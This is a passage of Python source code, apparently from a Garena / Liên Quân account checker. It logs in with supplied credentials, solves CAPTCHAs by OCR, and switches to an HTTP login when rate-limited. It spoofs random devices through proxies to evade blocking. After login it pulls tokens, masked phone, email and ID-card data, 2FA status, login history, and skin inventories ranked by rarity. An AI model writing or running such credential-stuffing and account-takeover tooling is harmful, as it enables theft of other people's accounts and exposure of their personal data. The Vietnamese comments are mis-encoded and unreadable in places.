                img = img.filter(ImageFilter.MedianFilter(size=3))
                img = img.point(lambda p: 0 if p < 140 else 255)
                buf = BytesIO()
                img.save(buf, format='PNG')
                content = buf.getvalue()
            except Exception:
                pass
        
        ocr = ddddocr.DdddOcr(show_ad=False)
        res = ocr.classification(content)
        if res:
            res = re.sub(r'[^A-Z0-9]', '', res.upper())
        return captcha_key, res
    except Exception:
        pass
    return "", ""


def _derive_login_key(password: str, salt: str, verify_code: str):
    """Matches login/b/b.java 3-arg constructor exactly.
    strA = MD5hex(password)
    xtea_key = SHA256(hex(SHA256(strA + salt)) + verify_code)[:16]
    pw_hash  = strA.encode('ascii')
    """
    md5hex     = hashlib.md5(password.encode('utf-8')).hexdigest()
    inner_raw  = hashlib.sha256((md5hex + salt).encode('utf-8')).digest()
    inner_hex  = inner_raw.hex()
    xtea_key   = hashlib.sha256((inner_hex + verify_code).encode('utf-8')).digest()[:16]
    pw_hash    = md5hex.encode('ascii')
    return xtea_key, pw_hash

# â”€â”€ MĂ£ lá»—i tá»« GxxData.Constant.Result (login/d.java, AnonymousClass8) â”€â”€â”€â”€â”€â”€â”€â”€â”€
# result=1 â†’ ERROR_AUTH       â†’ sai máº­t kháº©u
# result=2 â†’ ERROR_ACCOUNT_NOT_EXIST â†’ khĂ´ng cĂ³ tĂ i khoáº£n
# result=3 â†’ ERROR_CAPTCHA    â†’ server yĂªu cáº§u CAPTCHA (bá»‹ rate-limit/block IP)
# result=4 â†’ ERROR_AUTH_USER_BAN â†’ tĂ i khoáº£n bá»‹ ban
# result=5 â†’ ERROR_AUTH_SECURITY_BAN â†’ bá»‹ ban báº£o máº­t
_PREPARE_RESULT_MAP = {
    1: "INVALID",   # ERROR_AUTH - sai pass
    2: "NOT_FOUND", # ERROR_ACCOUNT_NOT_EXIST
    3: "CAPTCHA",   # ERROR_CAPTCHA - bá»‹ rate-limit, dĂ¹ng HTTP fallback
    4: "BANNED",    # ERROR_AUTH_USER_BAN
    5: "SEC_BANNED",# ERROR_AUTH_SECURITY_BAN
}

def _http_login_garena(account: str, password: str, app_id: int = 100054,
                       proxy=None, timeout: int = 15) -> dict:
    """HTTP API login fallback - dĂ¹ng khi TCP bá»‹ CAPTCHA (result=3).
    URL: https://{app_id}.connect.garena.com/api/login
    password = MD5hex(password)  (xem login/b/b.java)
    Tráº£ vá» dict vá»›i 'uid', 'access_token', 'open_id' náº¿u thĂ nh cĂ´ng,
    hoáº·c {'error': ..., 'error_code': ...} náº¿u tháº¥t báº¡i.
    """
    if not HAS_REQUESTS:
        return {'error': 'requests not available'}
    md5pw = hashlib.md5(password.encode('utf-8')).hexdigest()
    # Thu endpoint SSO (khong can CAPTCHA nhu TCP)
    url   = f"https://sso.garena.com/api/login"
    ts_ms = int(time.time() * 1000)
    params = {
        'app_id'      : str(app_id),
        'account'     : account,
        'password'    : md5pw,
        'redirect_uri': f'https://account.garena.com/',
        'format'      : 'json',
        'id'          : str(ts_ms),
    }
    # Danh sĂ¡ch thiáº¿t bá»‹ Android hiá»‡n Ä‘áº¡i Ä‘á»ƒ giáº£ láº­p
    DEVICE_PROFILES = [
        "SM-S918B ;Android 13;vi;vn;", # S23 Ultra
        "SM-G998B ;Android 12;vi;vn;", # S21 Ultra
        "Pixel 7 ;Android 13;vi;vn;",
        "SM-A525F ;Android 12;vi;vn;", # A52
        "RMX3370 ;Android 12;vi;vn;",  # Realme GT Neo 2
        "M2102J20SG ;Android 11;vi;vn;", # POCO X3 Pro
    ]
    ua_profile = random.choice(DEVICE_PROFILES)
    headers = {
        'User-Agent': f'GarenaMSDK/5.12.1({ua_profile})',
        'Accept'    : 'application/json',
    }
    try:
        resp = _requests.get(
            url, params=params, headers=headers,
            timeout=timeout, verify=False,
            proxies=_get_http_proxies(proxy),
            allow_redirects=False,
        )
        # Server tráº£ vá» redirect 302 vá»›i access_token trong Location khi thĂ nh cĂ´ng
        if resp.status_code in (301, 302):
            loc = resp.headers.get('Location', '')
            # TrĂ­ch access_token tá»« URL redirect
            m = re.search(r'access_token=([^&]+)', loc)
            m_uid = re.search(r'open_id=([^&]+)', loc)
            if m:
                return {
                    'access_token': m.group(1),
                    'open_id'     : m_uid.group(1) if m_uid else '',
                    '_method'     : 'http',
                }
        # Má»™t sá»‘ version tráº£ JSON trá»±c tiáº¿p
        if resp.status_code == 200:
            try:
                data = resp.json()
                if 'access_token' in data:
                    return {
                        'access_token': data['access_token'],
                        'open_id'     : str(data.get('open_id', '')),
                        '_method'     : 'http',
                    }
                # Lá»—i tá»« server
                return {
                    'error'     : data.get('error_description', data.get('error', 'unknown')),
                    'error_code': data.get('error', ''),
                }
            except Exception:
                pass
        return {'error': f'http_status={resp.status_code}'}
    except Exception as exc:
        return {'error': str(exc)}

def _build_login(account: str, password: str, salt: str, verify_code: str):
    xtea_key, pw_hash = _derive_login_key(password, salt, verify_code)
    user_status_bytes = _pf_varint(2, 4608)    # UserStatus { status=USER_STATUS_MOBILE_ACTIVE }
    # Fake thiáº¿t bá»‹ ngáº«u nhiĂªn hoĂ n toĂ n Ä‘á»ƒ trĂ¡nh block
    device_id = os.urandom(16)
    inner = (
        _pf_bytes(1, pw_hash)                +  # password_hash (MD5hex as ASCII bytes)
        _pf_varint(2, 0)                     +  # login_mode = LOGIN_NORMAL
        _pf_bytes(3, user_status_bytes)      +  # user_status sub-message
        _pf_bytes(4, device_id)                 # device_id
    )
    enc  = xtea_encrypt(inner, xtea_key)
    body = _pf_bytes(1, enc)                    # LoginRequest.data
    return body, xtea_key

# â”€â”€ Session-encrypted framing (post-login) â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
def _build_enc_frame(cmd: int, body: bytes, session_key: bytes) -> bytes:
    """Build a frame and encrypt payload with session_key (XTEA-CBC)."""
    hdr = (
        _pf_varint(1, PACKET_VERSION)   +
        _pf_varint(2, _next_id())       +
        _pf_varint(3, CMD_C2S_REQUEST)  +
        _pf_varint(4, cmd)              +
        _pf_varint(6, int(time.time()))
    )
    payload = struct.pack('>H', len(hdr)) + hdr + body
    enc_payload = xtea_encrypt(payload, session_key)
    return struct.pack('<I', len(enc_payload)) + enc_payload

def _recv_enc_frame(sock, session_key: bytes) -> tuple:
    """Receive and decrypt a session-encrypted frame."""
    size = struct.unpack('<I', _recvall(sock, 4))[0]
    enc_payload = _recvall(sock, size)
    payload = xtea_decrypt(enc_payload, session_key)
    hdr_len = struct.unpack('>H', payload[:2])[0]
    hdr  = _proto_decode(payload[2:2+hdr_len])
    body = payload[2+hdr_len:]
    return hdr, body

def _send_cmd(sock, cmd: int, body: bytes, session_key: bytes, max_tries: int = 5) -> tuple:
    """Send an encrypted command, skip spontaneous pushes, return matching response."""
    sock.sendall(_build_enc_frame(cmd, body, session_key))
    for _ in range(max_tries):
        hdr, resp_body = _recv_enc_frame(sock, session_key)
        resp_cmd = hdr.get(4, 0)
        if resp_cmd == cmd:
            return hdr, resp_body
        # Spontaneous push â€” skip and read next
    return {5: -1}, b''  # give up

# â”€â”€ Post-login info fetchers â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
def _fetch_login_info(sock, session_key: bytes) -> dict:
    """CMD 276: region, shells, timestamps, FB UID, last-login IP."""
    try:
        hdr, body = _send_cmd(sock, CMD_LOGIN_INFO_GET, b'', session_key)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(body)
        info = {}
        if 14 in fields:
            info['region'] = fields[14].decode('utf-8') if isinstance(fields[14], bytes) else str(fields[14])
        if 15 in fields:
            info['ccu'] = fields[15]
        # field[13]: shells balance (primary; field[1] value unverified â€” same for multiple accounts)
        if 13 in fields:
            acc = _proto_decode(fields[13]) if isinstance(fields[13], bytes) else {}
            if 1 in acc: info['shells'] = acc[1]
            if 2 in acc: info['topup_time'] = acc[2]
        # Timestamps â€” field[4]=account creation, field[5]=last login, field[2]=session expiry
        if 4 in fields: info['created_time'] = fields[4]      # account creation (~2019)
        if 5 in fields: info['last_login'] = fields[5]         # last login timestamp
        if 2 in fields: info['session_expiry'] = fields[2]     # token/session expiry (future)
        # field[17]: Facebook UID + link timestamp
        if 17 in fields:
            fb_proto = _proto_decode(fields[17]) if isinstance(fields[17], bytes) else {}
            if 1 in fb_proto:
                fb_uid_raw = fb_proto[1]
                info['fb_uid_login'] = fb_uid_raw.decode('utf-8') if isinstance(fb_uid_raw, bytes) else str(fb_uid_raw)
            if 2 in fb_proto:
                info['fb_link_time'] = fb_proto[2]
        # field[18]: last session info {1: unknown, 2: last_session_time, 3: {ip, country}}
        if 18 in fields:
            s18 = _proto_decode(fields[18]) if isinstance(fields[18], bytes) else {}
            if 2 in s18: info['last_session_time'] = s18[2]
            if 3 in s18:
                ip_proto = _proto_decode(s18[3]) if isinstance(s18[3], bytes) else {}
                if 2 in ip_proto:
                    ip_raw = ip_proto[2]
                    info['last_session_ip'] = ip_raw.decode('utf-8') if isinstance(ip_raw, bytes) else str(ip_raw)
                if 3 in ip_proto:
                    cc_raw = ip_proto[3]
                    info['last_session_country'] = cc_raw.decode('utf-8') if isinstance(cc_raw, bytes) else str(cc_raw)
        return info
    except Exception:
        return {}

def _fetch_user_basic(sock, uid: int, session_key: bytes) -> dict:
    """CMD 289: username, nickname, avatar_id."""
    try:
        user_entry = _pf_varint(1, 0) + _pf_varint(2, uid)  # version=0, uid
        body = _pf_bytes(1, user_entry)
        hdr, resp = _send_cmd(sock, CMD_USER_BASIC_INFO_LIST_GET, body, session_key)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(resp)
        if 1 not in fields:
            return {}
        user_data = _proto_decode(fields[1]) if isinstance(fields[1], bytes) else {}
        info = {}
        # tag1=version, tag2=uid, tag3=username, tag4=nickname, tag5=avatar_data
        if 2 in user_data:
            info['uid'] = user_data[2]
        if 3 in user_data:
            info['username'] = user_data[3].decode('utf-8') if isinstance(user_data[3], bytes) else str(user_data[3])
        if 4 in user_data:
            info['nickname'] = user_data[4].decode('utf-8') if isinstance(user_data[4], bytes) else str(user_data[4])
        return info
    except Exception:
        return {}

def _fetch_account_info(sock, session_key: bytes) -> dict:
    """CMD 342: password_secured, email_verified, account_secured, mobile_bound.
    Java protobuf: tag4=password_secured, tag5=email_verified, tag6=account_secured, tag7=mobile_bound."""
    try:
        hdr, body = _send_cmd(sock, CMD_USER_ACCOUNT_INFO_GET, b'', session_key)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(body)
        info = {}
        if 4 in fields: info['password_set'] = bool(fields[4])
        if 5 in fields: info['email_verified'] = bool(fields[5])
        if 6 in fields: info['account_secured'] = bool(fields[6])
        if 7 in fields: info['mobile_bound'] = bool(fields[7])
        return info
    except Exception:
        return {}

def _fetch_sso_key(sock, session_key: bytes) -> dict:
    """CMD 442: SSO key for HTTP APIs."""
    try:
        hdr, body = _send_cmd(sock, CMD_SSO_KEY_GET, b'', session_key)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(body)
        info = {}
        if 1 in fields:
            info['sso_key'] = fields[1].decode('utf-8') if isinstance(fields[1], bytes) else str(fields[1])
        if 2 in fields:
            info['expiry'] = fields[2]
        return info
    except Exception:
        return {}

def _fetch_session_token(sock, session_key: bytes, app_id: int = 0) -> dict:
    """CMD 278: session token for HTTP APIs (app_id=0 for system token)."""
    try:
        body = b'' if app_id == 0 else _pf_varint(1, app_id)
        hdr, resp = _send_cmd(sock, CMD_SESSION_TOKEN_GET, body, session_key)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(resp)
        info = {}
        if 1 in fields:
            info['session_token'] = fields[1].decode('utf-8') if isinstance(fields[1], bytes) else str(fields[1])
        if 2 in fields:
            info['expiry'] = fields[2]
        return info
    except Exception:
        return {}

def _fetch_recent_games(session_token: str, proxy=None) -> dict:
    """HTTP: recent played games from GameAppService."""
    if not HAS_REQUESTS or not session_token:
        return {}
    try:
        url = f"https://garenaapp.garenanow.com/api/user/get_recent_games?session_key={session_token}"
        resp = _requests.get(url, timeout=5, verify=False, proxies=_get_http_proxies(proxy))
        if resp.status_code == 200:
            data = resp.json()
            if 'error' not in data:
                return data
    except Exception:
        pass
    return {}

def _fetch_fb_info(sock, session_key: bytes) -> dict:
    """CMD 467: Check if Facebook is linked."""
    try:
        body = _pf_str(1, "")
        hdr, resp = _send_cmd(sock, CMD_FB_USER_INFO_GET, body, session_key)
        if hdr.get(5, 0) != 0:
            return {'fb_linked': False}
        fields = _proto_decode(resp)
        if 1 in fields:
            fb = _proto_decode(fields[1]) if isinstance(fields[1], bytes) else {}
            fb_uid = fb.get(4, 0)
            if fb_uid:
                return {'fb_linked': True, 'fb_uid': fb_uid}
        return {'fb_linked': False}
    except Exception:
        return {'fb_linked': False}

def _fetch_oauth_token(sock, session_key: bytes, app_id: int, response_type: int = 2) -> dict:
    """CMD 439: get OAuth token for a specific app. response_type: 1=CODE, 2=TOKEN."""
    try:
        body = (
            _pf_varint(1, app_id) +
            _pf_str(2, "") +
            _pf_varint(3, response_type) +
            _pf_str(4, "") +
            _pf_varint(5, 0) +
            _pf_varint(6, CLIENT_PLATFORM_ANDROID)
        )
        hdr, resp = _send_cmd(sock, CMD_APP_OAUTH_LOGIN, body, session_key)
        if hdr.get(5, 0) != 0:
            return {}
        fields = _proto_decode(resp)
        info = {}
        if 1 in fields:
            info['access_token'] = fields[1].decode('utf-8') if isinstance(fields[1], bytes) else str(fields[1])
        if 4 in fields:
            info['open_id'] = fields[4].decode('utf-8') if isinstance(fields[4], bytes) else str(fields[4])
        return info
    except Exception:
        return {}

def _fetch_account_security(sso_key: str, proxy=None) -> dict:
    """Fetch masked phone, email, CCCD, authen from account.garena.com via SSO."""
    if not HAS_REQUESTS or not sso_key:
        return {}
    try:
        sess = _requests.Session()
        if proxy:
            sess.proxies = _get_http_proxies(proxy)
        # Step 1: Exchange sso_key for session cookies
        ua = "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Mobile Safari/537.36"
        resp = sess.get(
            "https://sso.garena.com/api/universal/login",
            headers={"User-Agent": ua},
            params={
                "app_id": "10100",
                "sso_key": sso_key,
                "redirect_uri": "https://account.garena.com/",
            },
            verify=False, timeout=8, allow_redirects=False,
        )
        if resp.status_code != 200:
            return {}
        # Step 2: Fetch account init data
        resp2 = sess.get(
            "https://account.garena.com/api/account/init",
            headers={"User-Agent": ua},
            verify=False, timeout=8,
        )
        if resp2.status_code != 200:
            return {}
        data = resp2.json()
        if "error" in data:
            return {}
        ui = data.get("user_info", {})
        info = {}
        # Masked phone
        phone = ui.get("mobile_no", "")
        cc = ui.get("country_code", "")
        if phone and phone.replace("*", ""):
            info["masked_phone"] = f"+{cc} {phone}" if cc else phone
        else:
            info["masked_phone"] = ""
        # Masked email
        info["masked_email"] = ui.get("email", "")
        info["email_v"] = ui.get("email_v", 0)
        # CCCD / ID card
        info["idcard"] = ui.get("idcard", "")
        # Authen / 2FA
        info["authenticator_enable"] = ui.get("authenticator_enable", 0)
        info["two_step_verify"] = ui.get("two_step_verify_enable", 0)
        # FB from account init
        info["fb_connected"] = bool(ui.get("is_fbconnect_enabled"))
        info["fb_account"] = ui.get("fb_account")
        info["acc_country"] = ui.get("acc_country") or ""
        info["country"] = ui.get("country") or ""
        info["country_code"] = ui.get("country_code") or ""
        info["suspicious"] = 1 if ui.get("suspicious") else 0
        info["init_ip"] = data.get("init_ip", "")
        # Login history â€“ last 5 entries (field: timestamp, source, ip, country)
        raw_hist = data.get("login_history") or []
        hist = []
        for h in raw_hist[:5]:
            ts = int(h.get("timestamp", 0) or h.get("login_time", 0) or 0)
            dt_str = _dt.datetime.fromtimestamp(ts).strftime('%d-%m-%Y %H:%M') if ts else ''
            hist.append({
                "ip":      h.get("ip", ""),
                "country": h.get("country", ""),
                "game":    h.get("source", "") or h.get("game_name", "") or h.get("app_name", ""),
                "time":    dt_str,
            })
        info["login_history"] = hist
        # Sensitive operations â€“ last 5 entries (field: timestamp, operation, ip, country)
        raw_ops = data.get("sensitive_operation") or []
        ops = []
        for op in raw_ops[:5]:
            ts = int(op.get("timestamp", 0) or op.get("operation_time", 0) or op.get("op_time", 0) or 0)
            dt_str = _dt.datetime.fromtimestamp(ts).strftime('%d-%m-%Y %H:%M') if ts else ''
            ops.append({
                "type": op.get("operation", "") or op.get("operation_type", "") or op.get("op_type", ""),
                "ip":   op.get("ip", ""),
                "time": dt_str,
            })
        info["sensitive_ops"] = ops
        return info
    except Exception:
        return {}

def _fetch_uac_country(sso_key: str, proxy=None) -> str:
    """Fetch UAC country code from shop.garena.sg using sso_key, bypassing Datadome block."""
    if not HAS_REQUESTS or not sso_key:
        return ""
    try:
        import time
        sess = _requests.Session()
        if proxy:
            sess.proxies = _get_http_proxies(proxy)
        sess.cookies.set('sso_key', sso_key)
        token_url = "https://authgop.garena.com/oauth/token/grant"
        token_headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
            "Content-Type": "application/x-www-form-urlencoded"
        }
        token_data = f"client_id=10017&response_type=token&redirect_uri=https%3A%2F%2Fshop.garena.sg%2F%3Fapp%3D100082&format=json&id={int(time.time() * 1000)}"
        token_resp = sess.post(token_url, headers=token_headers, data=token_data, timeout=5, verify=False)
        access_token = token_resp.json().get('access_token')
        if access_token:
            inspect_url = "https://shop.garena.sg/api/auth/inspect_token"
            inspect_resp = sess.post(inspect_url, json={'token': access_token}, timeout=5, verify=False)
            uac = inspect_resp.json().get('uac')
            if uac:
                return str(uac).strip().upper()
    except Exception:
        pass
    return ""

# â”€â”€ LiĂªn QuĂ¢n skin ID classification â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
SKIN_SS = {
    '10705': 'Zephys SiĂªu viá»‡t', '10801': 'Gildur Tiá»‡c BĂ£i Biá»ƒn',
    "13316": "Valhein MĂ£ HĂ nh Váº¡n LĂ½", "14120": "Lauriel MĂ£ Äáº±ng Cá»­u Tháº¿",
    '10912': 'Veera A.I Love you', '10915': 'Veera Tháº¥t SĂ¡t - ThÆ°á»£ng Sinh',
    '11110': 'Violet Vá»£ ngÆ°á»i ta', '11113': 'Violet Huyáº¿t Ma Tháº§n',
    '11115': 'Violet Tháº§n long tá»· tá»·', '11202': 'Yorn Tháº¿ Tá»­ Nguyá»‡t Tá»™c',
    '11205': 'Yorn Long tháº§n soĂ¡i', '11212': 'Yorn Vá»‡ Binh ngĂ¢n hĂ ',
    '11604': 'Butterfly Ná»¯ QuĂ¡i Ná»•i Loáº¡n', '11614': 'Butterfly Kim ngÆ° tháº§n ná»¯',
    '11616': 'Butterfly ThĂ¡nh ná»¯ khá»Ÿi nguyĂªn', '11619': 'Butterfly Rockgirl SiĂªu Äáº³ng',
    '11808': 'Alice QuĂ¢n Nháº¡c Athanor', '12008': 'Mina Linh XĂ  yĂªu vÅ©',
    '12304': 'Maloch Äáº¡i TÆ°á»›ng Robot', '12606': 'Arduin Báº¡ch vá»‡ chiáº¿n giĂ¡p',
    '12608': 'Arduin Ngáº¡o Há»• HĂ n Äao', '12801': 'Lá»¯ Bá»‘ Tiá»‡c BĂ£i Biá»ƒn',
    '12806': 'Lá»¯ Bá»‘ TÆ° lá»‡nh Robot', '12812': 'Lá»¯ Bá»‘ Cá»­u ThiĂªn LĂ´i Tháº§n',
    '12907': 'Triá»‡u VĂ¢n Ká»µ sÄ© táº­n tháº¿', '13005': 'Airi Kiemono',
    '13006': 'Airi Báº¡ch Kiemono', '13104': 'Murad SiĂªu viá»‡t',
    '13108': 'Murad SiĂªu viá»‡t 2.0', '13109': 'Murad ChĂ­ tĂ´n tháº§n kiáº¿m',
    '13204': 'Hayate Tá»­ tháº§n vÅ© trá»¥', '13212': 'Hayate Thá»‘ng SoĂ¡i Dáº¡ Æ¯ng',
    '13302': 'Valhein VÅ© khĂ­ tá»‘i thÆ°á»£ng', '13313': 'Valhein Äá»‡ nháº¥t tháº§n thĂ¡m',
    '13609': 'Ilumia Kháº£i Huyá»n ThiĂªn Háº­u', '13612': 'Ilumia Ná»™ háº£i ThiĂªn ngÆ°',
    '13705': 'Paine Tá»­ xĂ  BĂ¡ tÆ°á»›c', '14104': 'Lauriel ThĂ¡nh quang sá»©',
    '14107': 'Lauriel Tinh vĂ¢n sá»©', '14109': 'Lauriel thiĂªn sá»© cĂ´ng nghá»‡',
    '14110': 'Lauriel Phi thiĂªn', '14117': 'Lauriel VÅ© khĂºc miĂªu áº£nh',
    '14118': 'Lauriel ThiĂªn ná»¯ Dáº¡ Æ¯ng', '14206': 'Natalya Nghiá»‡p Hoáº£ YĂªu Háº­u',
    '14404': 'Taara Tiá»‡c bĂ£i biá»ƒn', '15007': 'Nakroth LĂ´i Quang Sá»©',
    '15202': 'ÄiĂªu Thuyá»n Tiá»‡c bĂ£i biá»ƒn', '15204': 'ÄiĂªu Thuyá»n WaVe',
    '15211': 'ÄiĂªu Thuyá»n Tháº¥t Tá»‹ch TiĂªn Tá»­', '15409': 'Yena WaVe',
    '15413': 'Yena Tráº¥n YĂªu Tháº§n Lá»™c', '15611': 'Aleister HLV báº¥t báº¡i',
    '15704': 'Raz Chiáº¿n tháº§n Muay ThĂ¡i', '15705': 'Raz SiĂªu viá»‡t',
    '16607': 'Arthur SiĂªu Viá»‡t', '16703': 'Ngá»™ KhĂ´ng SiĂªu viá»‡t',
    '16705': 'Ngá»™ KhĂ´ng SiĂªu viá»‡t 2.0', '16710': 'Ngá»™ KhĂ´ng TĂ¢n niĂªn VĂµ Tháº§n',
    '16711': 'Ngá»™ KhĂ´ng Tháº§n GiĂ¡p XĂ­ch Diá»…m', '16712': 'Ngá»™ KhĂ´ng Tá» ThiĂªn VĂµ ThĂ¡nh',
    '17106': 'Cresht BĂ¡ch TÆ°á»›ng LĂ£o Tam', '17309': 'Fennik Phong Tranh ThĂ¡m XuĂ¢n',
    '18408': 'Helen BĂ© Hoa XuĂ¢n', '18702': 'Arum VÅ© khĂºc long há»•',
    '18704': 'Arum VÅ© khĂºc tháº§n sá»©', '19002': 'Tulen TĂ¢n Tháº§n ThiĂªn HĂ ',
    '19006': 'Tulen TĂ¢n tháº§n hoĂ ng kim', '19012': 'Tulen TĂ¢n niĂªn vá»‡ tháº§n',
    '19013': 'Tulen TiĂªu Dao VÅ© Tháº§n', '19509': 'Enzo SĂ¡t tháº§n Báº¡ch Há»•',
    '19605': 'Elsu Sá»© giáº£ táº­n tháº¿', '19609': 'Elsu Tráº¥n thiĂªn phi há»“',
    '50111': "Tel'Annas VÅ© khĂºc yĂªu há»“", '50117': "Tel'Annas ThiĂªn VÅ© Tháº§n Long",
    '50604': 'Omen Äao phá»§ táº­n tháº¿', '51003': 'Liliana Nguyá»‡t má»‹ ly',
    '51004': 'Liliana Tiá»ƒu thÆ¡ anh Ä‘Ă o', '51005': 'Liliana TĂ¢n nguyá»‡t má»‹ ly',
    '51009': 'Liliana WaVe', '51013': 'Liliana LÆ°u Thá»§y Tháº§n Long',
    '51208': 'Rourke BĂ¡ch TÆ°á»›ng LĂ£o Äáº¡i', '51306': 'Zata ChĂ­ tĂ´n TĂ  PhÆ°á»£ng',
    '51808': 'Quillen Nghá»‹ch thiĂªn long Ä‘áº¿', '52007': 'Veres Kimono',
    '52404': 'Capheny Kimono', '52709': 'Sephera BĂ¡ch nháº¡n ngĂ¢n linh',
    '53304': 'Laville Xáº¡ Tháº§n Tinh Vá»‡', '53309': 'Laville Vá»‡ binh giĂ¡ng sinh',
    '53503': 'Sinestrea Wave', '53703': 'Allain Tuyáº¿t sÆ¡n song kiáº¿m',
    '54802': 'Bijan HoĂ ng kim cÆ¡ giĂ¡p', '56703': 'Erin TĂ¬nh yĂªu cá»• tĂ­ch',
    '59901': 'Billow ThiĂªn TÆ°á»›ng - Äá»™ Ăch',
    '10603': 'Krixi Tiá»‡c BĂ£i Biá»ƒn', '51504': 'Richter Kiáº¿m tháº§n Susanoo',
    # --- new ---
    '10714': 'Zephys Ká»· NguyĂªn Há»• PhĂ¡ch',
    '10916': "Veera My Melody's Love", '11105': 'Violet Tiá»‡c bĂ£i biá»ƒn',
    '14213': 'Natalya Nguyá»‡t áº¢nh Kiáº¿m TiĂªn', '14214': "Natalya Kuromi's Heart",
    '15216': 'ÄiĂªu Thuyá»n Tuáº¿ HĂ n Äá»— QuyĂªn', '16304': 'Ryoma Samurai huyá»n thoáº¡i',
    '16311': 'Ryoma Maple Frost', '17408': 'Stuart SiĂªu TrĂ¹m pháº£n diá»‡n',
    '19109': 'Rouie Lá»¯ hĂ nh Thá»i khĂ´ng', '20601': 'Charlotte Hexsword',
    '52108': 'Florentino BĂ¡ vÆ°Æ¡ng Ă‚m nháº¡c', '52113': 'Florentino Ká»· NguyĂªn Há»• PhĂ¡ch',
    '52710': 'Sephera Nova Stardust', '53701': 'Allain Háº¯c kiáº¿m sÄ© Kirito',
    '54507': 'Yue Há»—n Äá»™n Tháº§n Ma', '54805': 'Bijan Lá»¯ HĂ nh Thá»i KhĂ´ng',
    '56704': 'Erin Huyá»…n áº¢nh Má»‹ Äiá»‡p', '59802': 'Bolt Baron ThiĂªn Phá»§',
    # --- new ---
    '50120': "Tel'annas Ká»· NguyĂªn Há»• PhĂ¡ch", '59902': 'Billow T-Rex Báº¥t Báº¡i',
    '15903': 'Dolia Nháº­t KĂ½ TĂ¬nh YĂªu', '15905': 'Dolia MĂ£ Khá»Ÿi ThiĂªn Ca',
    '51814': 'Quillen Tháº©m phĂ¡n TrÄƒng khuyáº¿t', '52908': 'Volkath Ma áº¢nh Tháº§n Äao',
    '56301': 'Heino Nháº­t KĂ½ TĂ¬nh YĂªu', '50121': "Tel'annas Tiá»‡c bĂ£i biá»ƒn",
    '15217': 'ÄiĂªu Thuyá»n Nháº­t Nguyá»‡t ThĂ¡nh Linh', '19016': 'Tulen ThiĂªn CÆ¡ Báº¡ch Tráº¡ch',
    '53612': 'Aoi Mikasa', '53611': 'Aoi BĂ¡ch thĂº triá»u Long',
    '53513': 'Sinestrea Äá»‹nh Vá»‹ Tuyá»‡t Äá»‘i', '54607': 'Teeri VĂ¢n Y Cáº©m TĂº',
    '54806': 'Bijan Giai Ä‘iá»‡u GiĂ¡ng Sinh', '11215': 'Yorn Conan Edogawa',
    '16612': 'Arthur Pompompurin Oath', '12913': 'Triá»‡u VĂ¢n Chiáº¿n Tháº§n VĂ´ Song',
    '53311': 'Laville Thá»£ SÄƒn Truy áº¢nh', '52014': 'Veres Idol GiĂ¡ng Sinh',
}

SKIN_SSS = {
    '10620': 'Krixi PhĂ¹ thá»§y thá»i khĂ´ng', '11107': 'Violet Thá»© nguyĂªn vá»‡ tháº§n',
    '11119': 'Violet Vá»ng nguyá»‡t Long CÆ¡', '11607': 'Butterfly PhÆ°á»£ng Cá»­u ThiĂªn',
    '12912': 'Triá»‡u VĂ¢n Minh Chung Long Äáº¿', '13011': 'Airi BĂ­ch háº£i thĂ¡nh ná»¯',
    '13015': 'Airi Thá»© nguyĂªn Vá»‡ tháº§n',
    '13116': 'Murad Tuyá»‡t tháº¿ tháº§n binh', '13118': 'Murad ThĂ¡nh LuĂ¢n Kiáº¿m ThĂ¡nh',
    '13210': 'Hayate Tu Di ThĂ¡nh Äáº¿', '14111': 'Lauriel Thá»© nguyĂªn vá»‡ tháº§n',
    '15009': 'Nakroth thá»© nguyĂªn vá»‡ tháº§n', '15013': 'Nakroth Quá»· thÆ°Æ¡ng liá»‡p Ä‘áº¿',
    '15015': 'Nakroth Báº¡ch diá»‡n chiáº¿n thÆ°Æ¡ng', '15412': 'Yena Huyá»n cá»­u thiĂªn',
    '15710': 'Raz BĂ£o vÅ© Cuá»“ng lĂ´i', '19007': 'Tulen ChĂ­ tĂ´n kiáº¿m tiĂªn',
    '19009': 'Tulen Tháº§n sá»© ST.L-79', '50105': "Tel'Annas Tháº§n sá»© F.E.E-X1",
    '50108': "Tel'Annas Thá»© nguyĂªn vá»‡ tháº§n", '50112': "Tel'Annas TĂ¢n niĂªn vá»‡ tháº§n",
    '50119': "Tel'Annas LĂ¢n Quang ThĂ¡nh Diá»‡u", '52011': 'Veres LÆ°u ly Long máº«u',
    '52414': 'Capheny CĂ n NguyĂªn Äiá»‡n Chá»§', '54307': 'Aya CĂ´ng chĂºa cáº§u vá»“ng',
    '54804': 'Bijan KĂ¬nh thiĂªn Long Ká»µ',
    # --- new (59702 moved to ANIME) ---
    '13314': 'Valhein Thá»© nguyĂªn vá»‡ tháº§n', '13613': 'Ilumia LÆ°á»¡ng Nghi Long Háº­u',
    "19908": "Eland'orr Má»™ng Giá»›i Tháº§n Chá»§", '51015': 'Liliana Ma PhĂ¡p Tá»‘i ThÆ°á»£ng',
}

SKIN_ANIME = {
    '10611': 'Krixi Anime', '10709': 'Zephys Inosuke Hashibira',
    '10914': 'Veera PhĂ¹ thá»§y Há»™i há»a', '11120': 'Violet Nobara Kugisaki',
    '11610': 'Butterfly Asuna Tia chá»›p', '11611': 'Butterfly Stacia',
    '11810': 'Alice Phi hĂ nh gia', '11812': 'Alice - Eternal Sailor Chibi Moon',
